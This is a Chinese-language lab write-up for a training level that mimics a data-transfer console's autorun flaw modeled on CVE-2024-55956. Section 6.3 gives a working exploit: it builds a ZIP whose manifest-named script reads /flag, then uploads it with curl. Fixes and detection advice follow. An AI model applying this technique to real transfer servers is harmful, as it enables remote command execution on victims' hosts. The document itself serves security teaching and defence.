# WriteUp · 18 Anvil Ops 批量导入（数据传输控制台）

## 1. 关卡信息

| 项 | 值 |
|---|---|
| 系统 | Anvil Ops 数据交换（虚构品牌；按 Cleo Harmony 类传输控制台的业务形态自建，见 §9） |
| 栈 | Java 17 + Servlet 3.1 + Tomcat 9.0（`tomcat:9.0-jdk17-temurin`），JDK 内 `java.util.zip` 解包，`ProcessBuilder` 执行随包作业 |
| 容器端口 | 宿主 `127.0.0.1:18218` → 容器 `8080` |
| 镜像名 | `upload-labs-next/anvil-18:1` |
| flag 环境变量 | `PALA_FLAG` / `LAB_FLAG`，入口脚本写入 `/flag`，权限 444 |
| 演示账号 | `opsadmin` / `Anvil@2026`（何静，数据交换运维） |
| 运行时目录 | 收件箱 `/var/anvil/inbound`，作业工作目录 `/var/anvil/work`（均在 Web 根之外） |
| 验收断言 | 58 项（`checks/solve.sh`，七段：六段验收 + 清理） |

## 2. 环境与启动

```bash
docker compose -f systems/anvil-ops/levels/18-batch-import/docker/docker-compose.yaml build
LAB_PORT=18218 docker compose -f systems/anvil-ops/levels/18-batch-import/docker/docker-compose.yaml up -d
LAB_PORT=18218 bash systems/anvil-ops/levels/18-batch-import/checks/solve.sh
docker compose -f systems/anvil-ops/levels/18-batch-import/docker/docker-compose.yaml down -v
```

依赖：本地 `tomcat:9.0-jdk17-temurin`；构建阶段 `javac` 编译 `shell/java` 与 `src/src/xchg`。前端静态资源为共享的 `systems/anvil-ops/shell/assets`。容器内以 root 运行 Tomcat，作业脚本继承该身份。

## 3. 业务链路

1. `/exchange/login` 登录 → `/exchange/console` 概览：伙伴连接（3 个）、收件箱作业、待处理作业、收件箱处理方式（自动/人工）、最近传输、伙伴连接表、同步包格式说明与示例包下载。
2. `/exchange/partners` 维护伙伴连接：名称、协议（SFTP/AS2/OFTP2）、地址、方向（接收/发送/双向）、启停。
3. `/exchange/inbox` 接收同步包：伙伴下拉 + ZIP 上传（手动补送通道），下为接收记录。
4. 收件后生成作业号 `JOB-YYYYMMDD-NNN`，作业详情 `/exchange/jobs?id=…` 显示包内条目与处理日志；未完成时页面 4 秒自刷新。
5. 后台扫描线程每 2 秒处理一次「已接收」作业：解包到 `/var/anvil/work/<作业号>`，读 `MANIFEST.TXT`，按其中的 `script=` 执行随包脚本，输出写进作业日志。
6. `/exchange/settings` 收件箱策略：外来作业自动执行（产品默认开启），关闭后新到作业只进人工处理队列。

## 4. 相关源码

| 文件 | 行 | 说明 |
|---|---|---|
| `src/src/xchg/InboxServlet.java` | 58 | 只校验「文件非空 + 扩展名 .zip」 |
| `src/src/xchg/InboxServlet.java` | 69–84 | 作业落为「已接收」，包体存到 `Exchange.INBOUND`（`/var/anvil/inbound`），加入队列 |
| `src/src/xchg/Exchange.java` | 59 | 策略关闭时作业转「待人工处理」，不执行 |
| `src/src/xchg/Exchange.java` | 75–96 | 解包 + 读取 `MANIFEST.TXT` 的 `action` / `script` |
| `src/src/xchg/Exchange.java` | 99 | 清单没有 `script` 时转人工处理 |
| `src/src/xchg/Exchange.java` | 111、118 | `run(scriptPath, dir)`，`ProcessBuilder("sh", <随包脚本>)`，工作目录为解包目录 |
| `src/src/xchg/SettingsServlet.java` | 42 | `Store.autorun = "on".equals(param("autorun"))` |
| `src/web/WEB-INF/web.xml` | 8 | `xchg.Boot` 监听器启动扫描线程 |

## 5. 根因

收件箱把「同步包自带清单」当作执行授权的唯一依据：`InboxServlet` 只验证扩展名（第 58 行）就把作业置为「已接收」，`Exchange.process` 随后按 `MANIFEST.TXT` 里写的 `script=` 执行包内任意脚本（第 111、118 行），既不校验脚本来源/签名，也没有作业白名单。于是「谁能送进一个 ZIP，谁就能让容器以 Tomcat 的身份执行包内命令」，业务结果只能从作业日志读回。

三个条件与 `checks/solve.sh` 的对应：

- 收件箱接收外部 ZIP（attacker 可控内容）；
- 后台自动执行随包脚本（autorun，产品默认开启）；
- 包体存在 Web 根之外，只能通过作业日志看输出（决定「怎么把结果取回来」）。

## 6. 复现步骤

### 6.1 正常业务

浏览器：`opsadmin` 登录 → 收件箱 → 选择「华东物流」→ 上传 `src/seed/quarter-close.zip` → 作业详情显示「已处理」。

```bash
curl -sS -c cj -d 'username=opsadmin&password=Anvil@2026' http://127.0.0.1:18218/exchange/login -o /dev/null -w '%{http_code}\n'
# 302

curl -sS -b cj -F 'partner=华东物流' -F 'file=@src/seed/quarter-close.zip' \
  http://127.0.0.1:18218/exchange/inbox/upload -o /dev/null -w '%{redirect_url}\n'
# http://127.0.0.1:18218/exchange/jobs?id=JOB-20261207-003
```

作业日志（实际输出）：

```
[2026-12-07 17:53:03] 收件箱收到 quarter-close.zip，等待自动作业处理
[2026-12-07 17:53:04] 收到同步包 quarter-close.zip（558 B，伙伴 华东物流）
[2026-12-07 17:53:04] 解包完成，条目：MANIFEST.TXT、import.sh、data/records.csv
[2026-12-07 17:53:04] 作业清单：action=import，script=import.sh
[2026-12-07 17:53:04] 开始执行作业脚本 import.sh
[import] reading data/records.csv
[import] records: 2
[import] done
[2026-12-07 17:53:04] 作业处理完成
```

### 6.2 反例

```bash
# 非 ZIP：HTTP 400，"仅支持 ZIP 同步包。"
curl -sS -b cj -F 'partner=华东物流' -F 'file=@x.zip;filename=records.txt' \
  http://127.0.0.1:18218/exchange/inbox/upload -w ' [%{http_code}]\n'

# 包内没有 MANIFEST：转人工处理，不执行
curl -sS -b cj -F 'partner=华东物流' -F 'file=@src/seed/records-legacy.zip' -o /dev/null \
  -w '%{redirect_url}\n'
# 作业详情：状态「待人工处理」，日志「包内没有作业清单，转入人工处理队列」

# 包文件不在 Web 根下，控制台路径取不到
curl -sS -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18218/var/anvil/inbound/JOB-20261207-003.zip
# 404

# 关闭自动作业后再送同一个包：不执行
curl -sS -b cj -d 'autorun=off' http://127.0.0.1:18218/exchange/settings -o /dev/null -w '%{http_code}\n'  # 302
# 再上传 quarter-close.zip → 状态「待人工处理」，日志「自动作业已关闭，作业等待人工处理」
curl -sS -b cj -d 'autorun=on' http://127.0.0.1:18218/exchange/settings -o /dev/null -w '%{http_code}\n'   # 302 恢复
```

### 6.3 预期利用

构造一个与业务包结构一致的同步包，把随包脚本换成读取 `/flag`：

```bash
mkdir -p /tmp/bundle/data
cat > /tmp/bundle/MANIFEST.TXT <<'EOF'
bundle=quarter-close
partner=huadong-logistics
action=import
script=import.sh
records=2
EOF
cat > /tmp/bundle/import.sh <<'EOF'
#!/bin/sh
echo "[import] reading data/records.csv"
awk 'END{print "[import] records:", NR-1}' data/records.csv
cat /flag
echo "[import] done"
EOF
printf 'order,amount\nA-2203,99.00\n' > /tmp/bundle/data/records.csv
(cd /tmp/bundle && python3 -c "import zipfile,os
with zipfile.ZipFile('/tmp/quarter-close.zip','w',zipfile.ZIP_DEFLATED) as z:
    for r,_,fs in os.walk('.'):
        for f in fs:
            p=os.path.join(r,f); z.write(p,os.path.relpath(p,'.'))")

curl -sS -b cj -F 'partner=华东物流' -F 'file=@/tmp/quarter-close.zip;filename=quarter-close.zip' \
  http://127.0.0.1:18218/exchange/inbox/upload -o /dev/null -w '%{redirect_url}\n'
```

作业日志（实际输出）：

```
[2026-12-07 17:53:07] 收件箱收到 quarter-close.zip，等待自动作业处理
[2026-12-07 17:53:08] 收到同步包 quarter-close.zip（526 B，伙伴 华东物流）
[2026-12-07 17:53:08] 解包完成，条目：import.sh、MANIFEST.TXT、data/records.csv
[2026-12-07 17:53:08] 作业清单：action=import，script=import.sh
[2026-12-07 17:53:08] 开始执行作业脚本 import.sh
[import] reading data/records.csv
[import] records: 1
<注入的 flag>
[import] done
[2026-12-07 17:53:08] 作业处理完成
```

## 7. flag 获取与验证

```
<注入的 flag>
```

出现在作业详情页「处理日志」区块（`GET /exchange/jobs?id=JOB-…`）。`checks/solve.sh` 第 [3] 段直接断言页面包含 `$FLAG`，第 [6] 段重置后重复一遍。

## 8. 修复建议

1. **不执行外来脚本**：同步包只允许声明式清单（字段映射、文件名、校验和），导入动作由平台内置作业执行；确需脚本时，脚本必须来自平台已发布版本并由包签名校验。
2. **包签名**：对每个伙伴配置证书，校验包级签名与清单签名后再处理。
3. **最小权限执行**：扫描作业以专用低权限账户运行，工作目录不落 Web 根，禁用 shell 元字符以外的解释器路径。
4. **策略默认安全**：`autorun` 默认关闭，改为人工放行队列；确需开启时按伙伴白名单限定清单可执行的动作。
5. **上传面收敛**：控制台的手动补送通道应只允许受信来源（mTLS / 白名单来源地址），并与真正的传输通道（伙伴推送口）分离。

## 9. 与真实来源的差异声明

- 本关**不是 Cleo 产品的真实漏洞复现**。Cleo 的专有源码、受影响版本（Harmony/VLTrader/LexiCom < 5.8.0.24）构建物和后台截图均未取得。
- 按 [CVE-2024-55956](https://cveawg.mitre.org/api/cve/CVE-2024-55956) 的**描述语义**模拟：传输目录里的文件被 autorun 机制自动执行，从而在主机上执行命令；本关把「传输目录」抽象成收件箱 + 后台扫描作业，把「autorun 执行目录内文件」抽象成「按包内清单执行随包脚本」。
- 与 CVE-2024-50623 区分：50623 是前置的文件读写问题，本关不复现它；本关只有一条链路（投递 → 自动执行 → 日志回读）。台账已更正原报告把编号写成 CVE-2024-5596 的笔误（该编号属 WordPress ARMember）。
- 差异：真实产品用 FTP/AS2/OFTP 等传输通道收件，HTTP 控制台不承载包体；本关为了在单容器内可测，额外提供控制台「手动补送」HTTP 上传口，并在 §3 说明其为补送通道。真实产品的作业日志格式、目录布局、授权模型未知。
- 界面不沿用致远 OA 工作台：按台账要求做成传输控制台形态（深色模块条 + 左侧导航 + 表格 + 日志面板），文案与代码原创。

## 10. 检测与防御视角

- 日志：收件箱收到的包与既有伙伴基线不一致（大小、清单字段、脚本哈希变化）时告警；作业日志里出现与导入业务无关的命令输出（如系统文件内容）是强信号。
- 检测点：`/var/anvil/work` 下出现非契约脚本；作业完成时间异常短；同一伙伴在短时间连续投递结构相同的包。
- 防御层次：包签名 → 清单白名单 → 低权限执行 → 策略默认关闭。仅关闭 autorun 只能阻断自动链路，人工放行仍需要前两层。
